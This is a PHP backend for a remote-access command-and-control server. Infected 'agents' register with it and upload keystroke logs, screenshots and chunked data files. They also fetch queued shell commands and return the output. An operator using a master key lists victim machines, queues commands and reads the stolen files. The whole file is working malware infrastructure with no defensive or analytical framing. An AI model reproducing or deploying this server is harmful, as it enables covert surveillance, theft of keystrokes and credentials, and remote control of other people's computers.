<?php
declare(strict_types=1);

$config = require __DIR__ . '/config.php';

// ─── Error handling ───
error_reporting(E_ALL);
ini_set('display_errors', '0');
ini_set('log_errors', '1');

// ─── Directories ───
foreach ([$config['data_dir'], $config['log_dir'], $config['upload_dir']] as $dir) {
    if (!is_dir($dir)) {
        mkdir($dir, 0755, true);
    }
}

// ─── Database connection ───
try {
    $pdo = new PDO(
        sprintf('%s:host=%s;dbname=%s;charset=%s', $config['db']['driver'], $config['db']['host'], $config['db']['database'], $config['db']['charset']),
        $config['db']['username'],
        $config['db']['password'],
        [
            PDO::ATTR_ERRMODE => PDO::ERRMODE_EXCEPTION,
            PDO::ATTR_DEFAULT_FETCH_MODE => PDO::FETCH_ASSOC,
            PDO::ATTR_EMULATE_PREPARES => false,
        ]
    );
} catch (PDOException $e) {
    http_response_code(500);
    die(json_encode(['error' => 'Database connection failed']));
}

// ─── Create tables ───
$pdo->exec("CREATE TABLE IF NOT EXISTS agents (
    id INT AUTO_INCREMENT PRIMARY KEY,
    agent_id VARCHAR(255) UNIQUE NOT NULL,
    token VARCHAR(64) NOT NULL,
    hostname VARCHAR(255) DEFAULT '',
    os VARCHAR(100) DEFAULT '',
    ip VARCHAR(45) DEFAULT '',
    last_seen DATETIME,
    created_at DATETIME DEFAULT CURRENT_TIMESTAMP,
    INDEX idx_agent_id (agent_id),
    INDEX idx_token (token)
) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4");

$pdo->exec("CREATE TABLE IF NOT EXISTS commands (
    id INT AUTO_INCREMENT PRIMARY KEY,
    agent_id VARCHAR(255) NOT NULL,
    command TEXT NOT NULL,
    status ENUM('pending','sent','completed','failed') DEFAULT 'pending',
    output MEDIUMTEXT,
    created_at DATETIME DEFAULT CURRENT_TIMESTAMP,
    completed_at DATETIME NULL,
    INDEX idx_agent_status (agent_id, status)
) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4");

$pdo->exec("CREATE TABLE IF NOT EXISTS logs (
    id INT AUTO_INCREMENT PRIMARY KEY,
    agent_id VARCHAR(255) NULL,
    action VARCHAR(100) NOT NULL,
    details TEXT,
    ip VARCHAR(45),
    user_agent VARCHAR(255),
    timestamp DATETIME DEFAULT CURRENT_TIMESTAMP,
    INDEX idx_timestamp (timestamp)
) ENGINE=InnoDB DEFAULT CHARSET=utf8mb4");

// ─── Helpers ───
function jsonResponse(array $data, int $code = 200): void {
    http_response_code($code);
    header('Content-Type: application/json');
    echo json_encode($data, JSON_PRETTY_PRINT | JSON_UNESCAPED_SLASHES);
    exit;
}

function logToDb(PDO $pdo, ?string $agentId, string $action, string $details = ''): void {
    $stmt = $pdo->prepare("INSERT INTO logs (agent_id, action, details, ip, user_agent, timestamp) VALUES (?, ?, ?, ?, ?, NOW())");
    $stmt->execute([$agentId, $action, $details, $_SERVER['REMOTE_ADDR'] ?? 'unknown', $_SERVER['HTTP_USER_AGENT'] ?? 'unknown']);
}

// ─── Authentication ───
$authType = null;
$agentId = null;
$masterKey = $config['secret_key'];

if (isset($_GET['key']) && hash_equals($masterKey, $_GET['key'])) {
    $authType = 'master';
} elseif (isset($_SERVER['HTTP_X_AGENT_TOKEN'])) {
    $token = $_SERVER['HTTP_X_AGENT_TOKEN'];
    $stmt = $pdo->prepare("SELECT agent_id FROM agents WHERE token = ?");
    $stmt->execute([$token]);
    $row = $stmt->fetch();
    if ($row) {
        $authType = 'agent';
        $agentId = $row['agent_id'];
    }
}

if (!$authType) {
    logToDb($pdo, null, 'auth_failed', 'Invalid credentials');
    jsonResponse(['error' => 'Unauthorized'], 403);
}

if ($authType === 'master') {
    $agentId = $_GET['agent_id'] ?? '';
}

$action = $_GET['action'] ?? $_POST['action'] ?? '';
$method = $_SERVER['REQUEST_METHOD'];

// ─── API Routes ───
try {
    switch ($action) {

        case 'register':
            if ($method !== 'POST') jsonResponse(['error' => 'POST required'], 405);
            $input = json_decode(file_get_contents('php://input'), true) ?? [];
            $newAgentId = trim($input['agent_id'] ?? '');
            $hostname = trim($input['hostname'] ?? '');
            $os = trim($input['os'] ?? '');
            if (!$newAgentId) jsonResponse(['error' => 'agent_id required'], 400);
            if (!preg_match('/^[a-zA-Z0-9\-_]+$/', $newAgentId)) jsonResponse(['error' => 'Invalid agent_id'], 400);

            $token = bin2hex(random_bytes(32));
            $stmt = $pdo->prepare("INSERT INTO agents (agent_id, token, hostname, os, ip, last_seen) VALUES (?, ?, ?, ?, ?, NOW()) ON DUPLICATE KEY UPDATE token = VALUES(token), hostname = VALUES(hostname), os = VALUES(os), ip = VALUES(ip), last_seen = NOW()");
            $stmt->execute([$newAgentId, $token, $hostname, $os, $_SERVER['REMOTE_ADDR']]);
            logToDb($pdo, $newAgentId, 'register', 'Agent registered/updated');
            jsonResponse(['token' => $token, 'agent_id' => $newAgentId]);

        case 'heartbeat':
            if ($authType !== 'agent') jsonResponse(['error' => 'Agent auth required'], 403);
            $stmt = $pdo->prepare("UPDATE agents SET hostname=?, os=?, ip=?, last_seen=NOW() WHERE agent_id=?");
            $stmt->execute([$_GET['hostname'] ?? '', $_GET['os'] ?? '', $_SERVER['REMOTE_ADDR'], $agentId]);
            logToDb($pdo, $agentId, 'heartbeat', 'Heartbeat received');
            jsonResponse(['status' => 'OK']);

        case 'upload':
            if ($authType !== 'agent') jsonResponse(['error' => 'Agent auth required'], 403);
            if ($method !== 'POST') jsonResponse(['error' => 'POST required'], 405);
            $type = $_GET['type'] ?? 'data';
            $chunk = (int)($_GET['chunk'] ?? 0);
            $data = file_get_contents('php://input');
            if ($data === false || empty($data)) jsonResponse(['error' => 'No data'], 400);

            $agentDir = $config['data_dir'] . $agentId . '/';
            if (!is_dir($agentDir)) mkdir($agentDir, 0755, true);

            $chunkFile = $agentDir . $type . '_chunk_' . $chunk . '.bin';
            file_put_contents($chunkFile, $data);

            if (strlen($data) < $config['chunk_size']) {
                $merged = '';
                for ($i = 0; $i <= $chunk; $i++) {
                    $f = $agentDir . $type . '_chunk_' . $i . '.bin';
                    if (file_exists($f)) {
                        $merged .= file_get_contents($f);
                        unlink($f);
                    }
                }
                file_put_contents($agentDir . $type . '_' . time() . '.dat', $merged);
                logToDb($pdo, $agentId, 'upload', "Completed upload type=$type size=" . strlen($merged));
            } else {
                logToDb($pdo, $agentId, 'upload', "Chunk $chunk type=$type");
            }
            jsonResponse(['status' => 'OK']);

        case 'keylog':
            if ($authType !== 'agent') jsonResponse(['error' => 'Agent auth required'], 403);
            $data = file_get_contents('php://input');
            $dir = $config['data_dir'] . $agentId . '/';
            if (!is_dir($dir)) mkdir($dir, 0755, true);
            file_put_contents($dir . 'keylog_' . time() . '.json', $data);
            logToDb($pdo, $agentId, 'keylog', 'Keylog received');
            jsonResponse(['status' => 'OK']);

        case 'upload_screenshot':
            if ($authType !== 'agent') jsonResponse(['error' => 'Agent auth required'], 403);
            $imageData = file_get_contents('php://input');
            $dir = $config['data_dir'] . $agentId . '/screenshots/';
            if (!is_dir($dir)) mkdir($dir, 0755, true);
            file_put_contents($dir . 'shot_' . time() . '.png', base64_decode($imageData));
            logToDb($pdo, $agentId, 'screenshot', 'Screenshot received');
            jsonResponse(['status' => 'OK']);

        case 'get_commands':
            if ($authType !== 'agent') jsonResponse(['error' => 'Agent auth required'], 403);
            $stmt = $pdo->prepare("SELECT id, command FROM commands WHERE agent_id=? AND status='pending' ORDER BY id ASC");
            $stmt->execute([$agentId]);
            $commands = $stmt->fetchAll();
            if ($commands) {
                $ids = array_column($commands, 'id');
                $placeholders = implode(',', array_fill(0, count($ids), '?'));
                $pdo->prepare("UPDATE commands SET status='sent' WHERE id IN ($placeholders)")->execute($ids);
                $result = array_map(fn($c) => ['id' => $c['id'], 'command' => $c['command']], $commands);
                jsonResponse($result);
            }
            jsonResponse([]);

        case 'send_output':
            if ($authType !== 'agent') jsonResponse(['error' => 'Agent auth required'], 403);
            $commandId = (int)($_GET['command_id'] ?? 0);
            $output = file_get_contents('php://input');
            $stmt = $pdo->prepare("UPDATE commands SET status='completed', output=?, completed_at=NOW() WHERE id=? AND agent_id=?");
            $stmt->execute([$output, $commandId, $agentId]);
            logToDb($pdo, $agentId, 'output', "Output for command $commandId");
            jsonResponse(['status' => 'OK']);

        case 'list_agents':
            if ($authType !== 'master') jsonResponse(['error' => 'Master auth required'], 403);
            $stmt = $pdo->query("SELECT agent_id, hostname, os, ip, last_seen FROM agents ORDER BY last_seen DESC");
            $agents = $stmt->fetchAll();
            $result = [];
            foreach ($agents as $a) {
                $status = (time() - (strtotime($a['last_seen']) ?: 0) < 300) ? 'ONLINE' : 'OFFLINE';
                $result[] = [
                    'agent_id' => $a['agent_id'],
                    'hostname' => $a['hostname'],
                    'os' => $a['os'],
                    'ip' => $a['ip'],
                    'last_seen' => $a['last_seen'],
                    'status' => $status
                ];
            }
            jsonResponse($result);

        case 'send_command':
            if ($authType !== 'master') jsonResponse(['error' => 'Master auth required'], 403);
            $command = $_GET['command'] ?? '';
            if (!$command || !$agentId) jsonResponse(['error' => 'command and agent_id required'], 400);
            $stmt = $pdo->prepare("INSERT INTO commands (agent_id, command) VALUES (?, ?)");
            $stmt->execute([$agentId, $command]);
            logToDb($pdo, $agentId, 'command_sent', "Command: $command");
            jsonResponse(['status' => 'Command queued']);

        case 'command_history':
            if ($authType !== 'master') jsonResponse(['error' => 'Master auth required'], 403);
            if (!$agentId) jsonResponse(['error' => 'agent_id required'], 400);
            $stmt = $pdo->prepare("SELECT id, command, status, output, created_at, completed_at FROM commands WHERE agent_id=? ORDER BY id DESC LIMIT 100");
            $stmt->execute([$agentId]);
            jsonResponse($stmt->fetchAll());

        case 'server_health':
            if ($authType !== 'master') jsonResponse(['error' => 'Master auth required'], 403);
            $dbOk = $pdo->query("SELECT 1") ? true : false;
            $dataWritable = is_writable($config['data_dir']);
            jsonResponse([
                'status' => 'OK',
                'database' => $dbOk ? 'OK' : 'FAIL',
                'data_dir_writable' => $dataWritable,
                'uptime' => trim(shell_exec('uptime')),
                'server_time' => date('c')
            ]);

        case 'get_agent_data':
            if ($authType !== 'master') jsonResponse(['error' => 'Master auth required'], 403);
            $dir = $config['data_dir'] . $agentId . '/';
            if (!is_dir($dir)) jsonResponse(['error' => 'Agent not found'], 404);
            $files = array_diff(scandir($dir), ['.', '..']);
            $result = [];
            foreach ($files as $f) {
                $path = $dir . $f;
                $result[] = [
                    'name' => $f,
                    'size' => is_file($path) ? filesize($path) : 0,
                    'modified' => date('Y-m-d H:i:s', filemtime($path))
                ];
            }
            jsonResponse($result);

        case 'read_file':
            if ($authType !== 'master') jsonResponse(['error' => 'Master auth required'], 403);
            $filename = $_GET['filename'] ?? '';
            if (!preg_match('/^[a-zA-Z0-9\-_\.]+$/', $filename)) jsonResponse(['error' => 'Invalid filename'], 400);
            $file = $config['data_dir'] . $agentId . '/' . $filename;
            $real = realpath($file);
            $base = realpath($config['data_dir'] . $agentId);
            if (!$real || strpos($real, $base) !== 0) jsonResponse(['error' => 'Access denied'], 403);
            logToDb($pdo, $agentId, 'file_read', "Read file: $filename");
            echo file_get_contents($real);
            exit;

        default:
            jsonResponse(['error' => 'Unknown action'], 400);
    }
} catch (Throwable $e) {
    logToDb($pdo, $agentId ?? null, 'exception', $e->getMessage());
    jsonResponse(['error' => 'Internal server error'], 500);
}